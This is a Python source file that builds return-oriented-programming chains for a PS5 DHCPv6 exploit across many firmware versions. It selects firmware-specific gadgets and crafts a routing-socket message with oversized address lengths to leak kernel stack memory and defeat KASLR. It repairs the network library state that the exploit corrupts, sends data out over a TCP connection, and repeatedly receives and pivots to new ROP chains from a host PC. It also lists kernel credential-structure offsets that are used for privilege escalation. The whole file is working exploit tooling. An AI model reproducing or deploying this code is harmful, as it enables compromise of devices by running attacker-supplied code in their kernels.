"""ROP chain builder for PS5 DHCPv6 exploit (4.03–13.60).

Firmware-aware gadget selection:
  set_args()  — reorders RDX/RSI for 4.xx–5.xx (mov_rdx_rsi fallback)
  set_r8()    — LK call_r14 (8.xx+) or LC call_rax (4.xx–7.xx) JOP
  pop_rdx()   — native 5a c3 (6.xx+) or mov rdx,rsi;ret (4.xx–5.xx)
"""
import struct
from offsets import LC_GADGETS, LK_WRAPPERS, SCENET, KERNEL, get_fw

KERNEL_OFFSETS = KERNEL

_active_fw = None

def set_firmware(fw):
    """Set the active firmware version for all offset lookups.
    Call once at startup before building any ROP chains."""
    global _active_fw, _lc, _lk, _sn
    global LC_POP_RDI, LC_POP_RSI, LC_POP_RDX, LC_POP_RAX, LC_POP_RCX
    global LC_PIVOT, LC_STORE, LC_RET, LC_LOAD_RDI, LC_POP_RBX_R14
    global LC_ADD_RAX_RDI, LC_CALL_RAX, LC_JMP_RAX, LC_MOV_R8_RBX_CALL_RAX
    global LC_MOV_RDX_RSI
    global LK, LK_SYSCTLBYNAME, LK_POP_RBX_R14, LK_KERNEL_DLSYM
    global N_SENDNOTIF, N_PLT_USLEEP, N_PLT_IOCTL, N_PLT_SOCKETEX
    global N_PLT_BIND, N_PLT_LISTEN, N_PLT_ACCEPT, N_PLT_READ, N_PLT_MEMCPY
    global N_PLT_PTHREAD_CREATE, N_PLT_PTHREAD_JOIN, N_PLT_MUTEX_UNLOCK
    global N_OFF_CONN_FD, N_OFF_TMR6, N_OFF_TMR6_HEAD
    global N_BUF_RECV, N_DATA_START, N_SESSION_HEAD
    global N_SYNC_OBJ_PTR, N_SYNC_SIGNAL, N_THREAD_EXIT

    _active_fw = fw
    _lc = get_fw(LC_GADGETS, fw)
    _lk = get_fw(LK_WRAPPERS, fw)
    _sn = get_fw(SCENET, fw)

    LC_POP_RDI   = _lc['pop_rdi']
    LC_POP_RSI   = _lc['pop_rsi']
    LC_POP_RDX   = _lc.get('pop_rdx')
    LC_POP_RAX   = _lc['pop_rax']
    LC_POP_RCX   = _lc['pop_rcx']
    LC_PIVOT     = _lc['pivot']
    LC_STORE     = _lc['store']
    LC_RET       = _lc['ret']
    LC_LOAD_RDI    = _lc['load_rdi']
    LC_POP_RBX_R14 = _lc['pop_rbx_r14']
    LC_ADD_RAX_RDI = _lc.get('add_rax_rdi')
    LC_MOV_R8_RBX_CALL_RAX = _lc.get('mov_r8_rbx_call_rax')
    LC_MOV_RDX_RSI = _lc.get('mov_rdx_rsi')
    LC_CALL_RAX    = _lc['call_rax']
    LC_JMP_RAX     = _lc['jmp_rax']

    LK = dict(_lk)
    LK_SYSCTLBYNAME = _lk['sysctlbyname']
    LK_POP_RBX_R14  = _lk['pop_rbx_r14']
    LK_KERNEL_DLSYM = _lk['kernel_dlsym']

    N_SENDNOTIF  = _sn['sendnotif']
    N_PLT_USLEEP = _sn['plt_usleep']
    N_PLT_IOCTL  = _sn['plt_ioctl']
    N_PLT_SOCKETEX = _sn['plt_socketex']
    N_PLT_BIND   = _sn['plt_bind']
    N_PLT_LISTEN = _sn['plt_listen']
    N_PLT_ACCEPT = _sn['plt_accept']
    N_PLT_READ   = _sn['plt_read']
    N_PLT_MEMCPY = _sn['plt_memcpy']
    N_PLT_PTHREAD_CREATE = _sn['plt_pthread_create']
    N_PLT_PTHREAD_JOIN   = _sn['plt_pthread_join']
    N_PLT_MUTEX_UNLOCK   = _sn['plt_pthread_mutex_unlock']
    N_OFF_CONN_FD    = _sn['buf_recv'] + 0x1000
    N_OFF_TMR6       = _sn['timer_mgr']
    N_OFF_TMR6_HEAD  = _sn['timer_mgr'] + 8
    N_BUF_RECV       = _sn['buf_recv']
    N_DATA_START     = _sn['data_start']
    N_SESSION_HEAD   = _sn['session_head']
    N_SYNC_OBJ_PTR   = _sn['sync_obj_ptr']
    N_SYNC_SIGNAL    = _sn.get('sync_signal')
    N_THREAD_EXIT    = _sn.get('thread_exit')

set_firmware('13.20')

# ═══════════════════════════════════════════════════════════════════
# Kernel structure offsets (universal across PS5 FW)
# ═══════════════════════════════════════════════════════════════════
PROC_P_UCRED   = 0x40;  PROC_P_FD     = 0x48
PROC_P_PID     = 0xBC;  PROC_P_VMSPACE = 0x200
PROC_P_DYNLIB  = 0x3E8

UCRED_CR_UID       = 0x04;  UCRED_CR_RUID      = 0x08
UCRED_CR_SVUID     = 0x0C;  UCRED_CR_NGROUPS   = 0x10
UCRED_CR_RGID      = 0x14;  UCRED_CR_SVGID     = 0x18
UCRED_CR_PRISON    = 0x30
UCRED_CR_SCECAPS1  = 0x60;  UCRED_CR_SCECAPS0  = 0x68

AF_ROUTE = 17; AF_INET = 2; AF_UNIX = 1
SOCK_RAW = 3; SOCK_STREAM = 1; SOCK_DGRAM = 2
RTM_VERSION = 5; RTM_GET = 4
RTA_DST = 0x01; RTA_AUTHOR = 0x40
FIONBIO = 0x8004667E; PAGE_SIZE = 0x4000

JB_ATTR   = 0x80

# ═══════════════════════════════════════════════════════════════════
# AIO constants
# ═══════════════════════════════════════════════════════════════════
AIO_REQ_SIZE = 0x28


# ═══════════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════════

def pk(v):
    return struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF)


def wrap(chain, base_addr):
    """[+0x38]=new_rsp(base+0x48), [+0x48]=dummy, [+0x50+]=chain."""
    hdr = bytearray(0x50)
    struct.pack_into('<Q', hdr, 0x38, base_addr + 0x48)
    return bytes(hdr) + chain


def build_rtm_get():
    """Build RTM_GET message for KASLR leak.

    sizeof(rt_msghdr) = 0x98 on PS5 (FreeBSD x86_64).
    DST at +0x98: oversized sin_len=0x58 → kernel copies extra stack bytes.
    AUTHOR at +0xF0: sin_len=0xFF → 255 bytes of kernel stack leaked.
    Total: 0x1EF bytes.
    """
    m = bytearray(0x1EF)
    # rt_msghdr
    struct.pack_into('<H', m, 0x00, 0x98)   # rtm_msglen (updated below)
    m[0x02] = RTM_VERSION                     # rtm_version = 5
    m[0x03] = RTM_GET                         # rtm_type = 4
    struct.pack_into('<i', m, 0x0C, RTA_DST | RTA_AUTHOR)  # rtm_addrs = 0x41
    struct.pack_into('<i', m, 0x14, 0x1234)  # rtm_seq

    # DST sockaddr_in at +0x98 (right after rt_msghdr)
    m[0x98] = 0x58                            # sin_len = 0x58 (oversized!)
    m[0x99] = AF_INET                         # sin_family = 2
    struct.pack_into('<I', m, 0x9C, 0x0100007F)  # sin_addr = 127.0.0.1

    # Update rtm_msglen after DST
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58)  # = 0xF0

    # AUTHOR sockaddr at +0xF0
    m[0xF0] = 0xFF                            # sin_len = 0xFF (oversized!)
    m[0xF1] = 28                               # sin_family = AF_INET6

    # Final rtm_msglen
    struct.pack_into('<H', m, 0x00, 0x98 + 0x58 + 0xFF)  # = 0x1EF

    return bytes(m)


def _build_aio_reqs(count, fd=0xFFFFFFFF, nbyte=0, buf_addr=0, result_addr=0):
    """Build an array of SceKernelAioRWRequest structures."""
    data = bytearray(count * AIO_REQ_SIZE)
    for i in range(count):
        off = i * AIO_REQ_SIZE
        struct.pack_into('<Q', data, off + 0x00, 0)          # offset
        struct.pack_into('<Q', data, off + 0x08, nbyte)      # nbyte
        struct.pack_into('<Q', data, off + 0x10, buf_addr)   # buf
        struct.pack_into('<Q', data, off + 0x18, result_addr) # result
        struct.pack_into('<i', data, off + 0x20, fd if fd < 0x80000000 else fd - 0x100000000)
    return bytes(data)


# ═══════════════════════════════════════════════════════════════════
# ROP chain builder
# ═══════════════════════════════════════════════════════════════════

class Rop:
    def __init__(self, N, LC, LK_base, base_addr, conn_fd_loc=None):
        self.N, self.LC, self.LK_base = N, LC, LK_base
        self.base = base_addr
        self.conn_fd_loc = conn_fd_loc if conn_fd_loc is not None else N + N_OFF_CONN_FD
        self.buf = bytearray()
        self._links = []
        self._has_ending = False

    def pos(self): return len(self.buf)
    def addr(self, off): return self.base + off
    def _lc(self, o): return self.LC + o
    def _lk(self, name): return self.LK_base + LK[name]
    def _n(self, o): return self.N + o

    def qw(self, v): self.buf += pk(v)
    def nop(self): self.qw(self._lc(LC_RET))
    def pop_rdi(self, v): self.qw(self._lc(LC_POP_RDI)); self.qw(v)
    def pop_rsi(self, v): self.qw(self._lc(LC_POP_RSI)); self.qw(v)
    def pop_rdx(self, v):
        """Set RDX. On 5.xx this clobbers RSI — use set_args() instead."""
        if LC_POP_RDX is not None:
            self.qw(self._lc(LC_POP_RDX)); self.qw(v)
        elif LC_MOV_RDX_RSI is not None:
            self.qw(self._lc(LC_POP_RSI)); self.qw(v)
            self.qw(self._lc(LC_MOV_RDX_RSI))
        else:
            raise RuntimeError('No RDX-loading gadget for this firmware')

    def set_args(self, a1, a2, a3, a4=None):
        """Set RDI/RSI/RDX (and optionally RCX) with correct ordering.
        On 5.xx, sets RDX before RSI to avoid clobbering."""
        self.pop_rdi(a1)
        if LC_POP_RDX is None:
            self.pop_rdx(a3)
            self.pop_rsi(a2)
        else:
            self.pop_rsi(a2)
            self.pop_rdx(a3)
        if a4 is not None:
            self.pop_rcx(a4)
    def pop_rcx(self, v): self.qw(self._lc(LC_POP_RCX)); self.qw(v)
    def pop_rax(self, v): self.qw(self._lc(LC_POP_RAX)); self.qw(v)
    def store(self): self.qw(self._lc(LC_STORE))
    def pivot(self): self.qw(self._lc(LC_PIVOT))

    def call_lk(self, name): self.qw(self._lk(name))
    def call_n(self, off): self.qw(self._n(off))

    def set_r8(self, value):
        """Set R8 via JOP. Uses mov r8,rbx;call r14 (8.xx+) or
        mov r8,rbx;call rax (7.xx) depending on gadget availability."""
        if 'mov_r8_rbx_call_r14' in LK:
            self.qw(self.LK_base + LK_POP_RBX_R14)
            self.qw(value)
            self.qw(self._lc(LC_POP_RDI))        # r14 = trash eater
            self.qw(self.LK_base + LK['mov_r8_rbx_call_r14'])
        elif LC_MOV_R8_RBX_CALL_RAX is not None:
            self.qw(self._lc(LC_POP_RBX_R14))
            self.qw(value)
            self.qw(0)                            # r14 = don't care
            self.pop_rax(self._lc(LC_POP_RDI))   # rax = trash eater
            self.qw(self._lc(LC_MOV_R8_RBX_CALL_RAX))
        else:
            raise RuntimeError('No R8-loading gadget available for this firmware')

    def align(self):
        """Add NOP if needed so the NEXT function call lands at an odd index.
        Call this before starting a pop_rdi/rsi/rdx/rcx + call sequence.
        Any number of 2-entry pops followed by a 1-entry call preserves parity."""
        if (self.pos() // 8) % 2 == 0:
            self.nop()

    def notif(self, addr): self.align(); self.pop_rdi(addr); self.call_n(N_SENDNOTIF)
    def notif_slot(self):
        """Emit a patchable notification. Returns the slot offset to patch
        with r.set(slot, r.addr(msg_data_off)). Align is done first."""
        self.align()
        slot = self.pos() + 8
        self.pop_rdi(0)
        self.call_n(N_SENDNOTIF)
        return slot
    def sleep(self, us): self.align(); self.pop_rdi(us); self.call_n(N_PLT_USLEEP)

    def phase0(self):
        """Standard chain startup: pipe2 x2 + full net state repair."""
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.pop_rdi(0); self.pop_rsi(0); self.call_lk('pipe2')
        self.repair_net_state()

    def repair_timer_mgr(self):
        """Null out the timer_mgr head pointer corrupted by the exploit's heap unlink.
        Call after PHASE0 so subsequent timer ticks don't follow a dangling pointer."""
        self.pop_rax(0)
        self.pop_rdi(self.N + N_OFF_TMR6_HEAD)
        self.store()

    def repair_net_state(self):
        """Full repair of libSceNet data section after DHCPv6 exploit.

        Fixes all corruption from the exploit's exchanges:
          - timer_mgr_head (N+0x65230): zeroed (dangling timer chain)
          - data_start (N+0x49160): restored to N+0x49170
          - session_list_head (N+0x65218,0x65220): zeroed (dangling fake session)
          - BSS unlink artifacts (N+0x50008,0x50010): zeroed (FreeChunk
            unlink writes fd/bk to these benign BSS addresses)"""
        N = self.N
        LOAD = self.LC + LC_LOAD_RDI
        tmr = N_OFF_TMR6
        sh = N_SESSION_HEAD

        # Zero: timer_mgr, session_list, BSS artifacts, ALL DHCPv6 globals
        self.pop_rax(0)
        self.pop_rdi(N + N_OFF_TMR6_HEAD);  self.store()
        self.pop_rdi(N + tmr + 0x10);       self.store()  # timer free_head
        self.pop_rdi(N + tmr + 0x18);       self.store()  # timer free_tail
        self.pop_rdi(N + sh);               self.store()  # session_list.next
        self.pop_rdi(N + sh + 8);           self.store()  # session_list.prev
        self.pop_rdi(N + 0x50008);          self.store()  # BSS unlink artifact
        self.pop_rdi(N + 0x50010);          self.store()  # BSS unlink artifact
        # Zero DHCPv6 globals: fds, thread, memory, state flags
        for off in range(sh, sh + 0x58, 8):
            self.pop_rdi(N + off);          self.store()
        # Restore data_start to correct buffer base
        self.pop_rax(N + N_BUF_RECV)
        self.pop_rdi(N + N_DATA_START)
        self.store()
        # Release sceNetSync(3) — the DHCPv6 thread holds this lock.
        # Unlock mutex, then signal so the next waiter can proceed.
        self.pop_rdi(N + N_SYNC_OBJ_PTR)
        self.qw(LOAD)                       # RAX = sync_obj ptr
        unlock_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()                         # save for unlock
        # Unlock mutex (sync_obj + 0x00 = mutex)
        self.align()
        self.set(unlock_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.qw(N + N_PLT_MUTEX_UNLOCK)
        # Signal: sceNetSyncSignal(sync_id=3, value=1)
        # This sets signal value and broadcasts condvar.
        self.align()
        self.pop_rdi(N + N_SYNC_OBJ_PTR)
        self.qw(LOAD)                       # RAX = sync_obj
        sig_slot = self.pos() + 8
        self.pop_rdi(0)
        self.store()
        self.align()
        self.set(sig_slot, self.addr(self.pos() + 8))
        self.pop_rdi(0)                      # patched to sync_obj
        self.pop_rsi(1)                      # signal value = 1
        self.qw(N + N_SYNC_SIGNAL)

    def call5_lk(self, name, a1, a2, a3, a4):
        """Call a 5-arg LK function.  5th arg (R8) is stale — OK for
        sysctlbyname writes (R8 ≥ 4) and aio_multi_wait mode 0 (unused)."""
        self.pop_rdi(a1); self.pop_rsi(a2); self.pop_rdx(a3); self.pop_rcx(a4)
        self.call_lk(name)

    def sysctlbyname_read(self, name_addr, out_addr, lenp_addr):
        """sysctlbyname(name, out, &len, NULL, 0) — read a sysctl value."""
        self.align()
        self.call5_lk('sysctlbyname', name_addr, out_addr, lenp_addr, 0)

    def sysctlbyname_write(self, name_addr, val_addr):
        """sysctlbyname(name, 0, 0, &val, 4) — write a sysctl int.
        R8=newlen must be 4 (sizeof(int)). Set via JOP."""
        self.align()
        self.set_r8(4)
        self.set_args(name_addr, 0, 0, val_addr)
        self.call_lk('sysctlbyname')

    def sysctl_read(self, mib_addr, miblen, out_addr, lenp_addr):
        """__sysctl(mib, len, out, &outlen, NULL, 0).
        R8/R9 are stale but ignored since newp(RCX)=0."""
        self.align()
        self.set_args(mib_addr, miblen, out_addr, lenp_addr)
        self.call_lk('__sysctl')

    def ioctl_n(self, fd, request, arg):
        """ioctl(fd, request, arg) via libSceNet PLT — 3 args."""
        self.align()
        self.set_args(fd, request, arg)
        self.call_n(N_PLT_IOCTL)

    def aio_multi_wait_mode0(self, ids_addr, nids, states_addr, timeout_addr):
        """Call aio_multi_wait(ids, nids, states, mode=0, timeout) via JOP.

        R8 (timeout) has no pop gadget. Uses set_r8 JOP, then raw syscall."""
        self.align()
        self.set_r8(timeout_addr)

        SYS_AIO_MULTI_WAIT = 0x297
        self.pop_rax(SYS_AIO_MULTI_WAIT)
        self.set_args(ids_addr, nids, states_addr, 0)
        self.qw(self.LK_base + LK['clean_syscall'])

    def halt(self):
        """Park this ROP thread even if a signal interrupts usleep().

        LC_PIVOT loads RSP from [RDI+0x38], then pops RDI and returns. Its
        fake frame below resets RSP to the qword before the sleep sequence;
        the pop consumes that qword and ret enters the sequence again.
        """
        dummy_off = self.pos()
        self.nop()
        self.sleep(0x7FFFFFFF)
        frame_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        frame_off = self.zeros(0x40)
        self.set(frame_slot, self.addr(frame_off))
        self.set(frame_off + 0x38, self.addr(dummy_off))
        self._has_ending = True
        return dummy_off, frame_off

    def exit_thread(self):
        """Cleanly terminate the current thread via thr_exit(NULL).
        WARNING: crashes if the thread holds a lock — use exit_thread_clean()
        for the DHCPv6 timer thread which holds sceNetSync(3)."""
        SYS_THR_EXIT = 431
        if (self.pos() // 8) % 2 == 0:
            self.nop()
        self.pop_rax(SYS_THR_EXIT)
        self.pop_rdi(0)
        self.qw(self.LK_base + LK['clean_syscall'])
        self._has_ending = True

    def exit_thread_clean(self):
        """Full DHCPv6 teardown + thread exit, enabling re-exploitation.

        Replicates sceNetAddrConfig6Stop's cleanup path:
          1. Close DHCPv6 socket (N+0x65248), RA socket (N+0x6524c), epoll (N+0x65250)
          2. Zero all DHCPv6 globals (0x65248-0x65268)
          3. SignalDhcp6EventLoop() — releases sceNetSync(3)
          4. sceNetThreadExit() — calls scePthreadExit(0)

        After this, sceNetAddrConfig6Start can reinitialize from scratch.
        NOTE: "Test Internet Connection" may crash on reinit since the DHCPv6
        subsystem state is only partially reconstructable. This is preferable
        to halt(), whose usleep(0x7FFFFFFF) expires after ~36 minutes and
        crashes SceShellCore when the pivot reads stale memory."""
        LOAD = self.LC + LC_LOAD_RDI       # mov rax,[rdi]; ret
        sh = N_SESSION_HEAD

        # Close 3 fds: load fd from global, store into close's RDI, call close
        for fd_delta in [0x30, 0x34, 0x38]:
            self.pop_rdi(self.N + sh + fd_delta)
            self.qw(LOAD)                   # RAX = fd value
            fd_slot = self.pos() + 8
            self.pop_rdi(0)
            self.store()                    # [fd_slot] = fd
            self.align()
            self.set(fd_slot, self.addr(self.pos() + 8))
            self.pop_rdi(0)                 # patched with fd
            self.call_lk('close')

        # Zero DHCPv6 globals (5 qwords from session_head+0x30)
        self.pop_rax(0)
        for delta in [0x30, 0x38, 0x40, 0x48, 0x50]:
            self.pop_rdi(self.N + sh + delta)
            self.store()

        # Release sync lock + exit thread
        self.align()
        self.call_n(_sn['signal_eventloop'])
        self.align()
        self.call_n(_sn['thread_exit'])
        self._has_ending = True

    def tcp_send(self, length):
        """Send `length` bytes to PC via the exploit's TCP connection.
        Returns the buf_slot offset — caller patches it with r.set(buf_slot, r.addr(data)).
        Call AFTER emitting all code that produces the data to send."""
        conn_fd_loc = self.conn_fd_loc
        self.align()
        _mcpy_dst = self.pos() + 8
        self.set_args(0, conn_fd_loc, 8)
        self.call_n(N_PLT_MEMCPY)

        _tcp_fd = self.target()
        self.pop_rdi(0)
        if LC_POP_RDX is None:
            self.pop_rdx(length)
            buf_slot = self.pos() + 8
            self.pop_rsi(0)           # → data buffer (caller patches)
        else:
            buf_slot = self.pos() + 8
            self.pop_rsi(0)           # → data buffer (caller patches)
            self.pop_rdx(length)
        self.call_lk('write')

        self.set(_mcpy_dst, self.addr(_tcp_fd))
        return buf_slot

    def reload_loop(self, dest, size=0x10000, conn_fd_loc=None, pre_sleep_us=0):
        """Read next ROP chain from TCP and pivot to it.
        dest: address to read the new chain into (and pivot to).
        pre_sleep_us: microseconds to sleep before read(), giving TCP time
            to reassemble multi-segment chains (0 = no sleep).
        Emits code + data; call AFTER all other code, BEFORE r.build().
        Returns the receive-buffer and pivot operand slots for diagnostic
        variants; at runtime this is a terminal sequence (never returns)."""
        if conn_fd_loc is None:
            conn_fd_loc = self.conn_fd_loc

        if pre_sleep_us:
            self.sleep(pre_sleep_us)

        # memcpy conn_fd → read's fd slot
        self.align()
        mcpy_dst = self.pos() + 8
        self.set_args(0, conn_fd_loc, 8)
        self.call_n(N_PLT_MEMCPY)

        # recvfrom(conn_fd, dest, size, MSG_WAITALL, NULL, NULL)
        # MSG_WAITALL ensures the kernel waits for ALL bytes — no partial reads.
        # R8=NULL via JOP.
        MSG_WAITALL = 0x40
        SYS_RECVFROM = 0x1D

        self.align()
        self.set_r8(0)

        self.pop_rax(SYS_RECVFROM)
        rd_fd = self.target()
        self.pop_rdi(0)                           # fd (patched by memcpy)
        if LC_POP_RDX is None:
            self.pop_rdx(size)                    # len
            rsi_recv = self.pos() + 8
            self.pop_rsi(0)                       # buf = dest (patched)
        else:
            rsi_recv = self.pos() + 8
            self.pop_rsi(0)                       # buf = dest (patched)
            self.pop_rdx(size)                    # len
        self.pop_rcx(MSG_WAITALL)                 # flags → R10
        self.qw(self.LK_base + LK['clean_syscall'])

        # pivot to new chain (dest has [+0x38]=new_rsp from wrap())
        pivot_slot = self.pos() + 8
        self.pop_rdi(0)
        self.pivot()

        # patch forward references
        self.set(mcpy_dst, self.addr(rd_fd))
        self.set(rsi_recv, dest)
        self.set(pivot_slot, dest)
        self._has_ending = True
        return rsi_recv, pivot_slot

    def reload_loop_selected(self, size=0x10000, conn_fd_loc=None):
        """Reload at an address received from the host into this chain's data.

        The caller places an 8-byte address after the terminal reload code and
        patches the returned source slots to point to it. Copying that address
        into both future operands keeps recvfrom and the pivot in sync.
        """
        source_slots = []
        dest_slots = []
        for _ in range(2):
            self.align()
            dest_slots.append(self.pos() + 8)
            self.pop_rdi(0)
            if LC_POP_RDX is None:
                self.pop_rdx(8)
                source_slots.append(self.pos() + 8)
                self.pop_rsi(0)
            else:
                source_slots.append(self.pos() + 8)
                self.pop_rsi(0)
                self.pop_rdx(8)
            self.call_n(N_PLT_MEMCPY)

        recv_slot, pivot_slot = self.reload_loop(
            0, size=size, conn_fd_loc=conn_fd_loc)
        self.set(dest_slots[0], self.addr(recv_slot))
        self.set(dest_slots[1], self.addr(pivot_slot))
        return source_slots

    def store_slot(self):
        off = self.pos() + 8
        self.pop_rdi(0); self.store()
        return off

    def target(self):
        return self.pos() + 8

    def link(self, s, t):
        self._links.append((s, t))

    def place(self, data):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos()
        self.buf += data
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def place_qw(self, v):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.qw(v); return off

    def zeros(self, n):
        while self.pos() % 8: self.buf += b'\x00'
        off = self.pos(); self.buf += b'\x00' * n
        while self.pos() % 8: self.buf += b'\x00'
        return off

    def set(self, off, v):
        struct.pack_into('<Q', self.buf, off, v & 0xFFFFFFFFFFFFFFFF)

    def validate(self):
        """Check that the first few qwords look like code addresses, not data.
        Catches the common bug of placing string data before ROP gadgets.
        Only flags values where >=4 of the 8 bytes are printable ASCII."""
        if len(self.buf) < 16:
            return
        for i in range(min(4, len(self.buf) // 8)):
            qw = struct.unpack_from('<Q', self.buf, i * 8)[0]
            if qw == 0:
                continue
            chunk = self.buf[i*8:i*8+8]
            n_printable = sum(1 for b in chunk if 0x20 <= b <= 0x7E)
            if n_printable >= 5:
                raise ValueError(
                    f'Chain validation: qword {i} at offset 0x{i*8:x} looks like '
                    f'ASCII data ({chunk!r}), not a gadget. '
                    f'Did you place() data before ROP code?')

    def build(self, auto_ending=True):
        if auto_ending and not self._has_ending:
            self.exit_thread_clean()
        for s, t in self._links:
            struct.pack_into('<Q', self.buf, s, self.addr(t))
        self.validate()
        return bytes(self.buf)
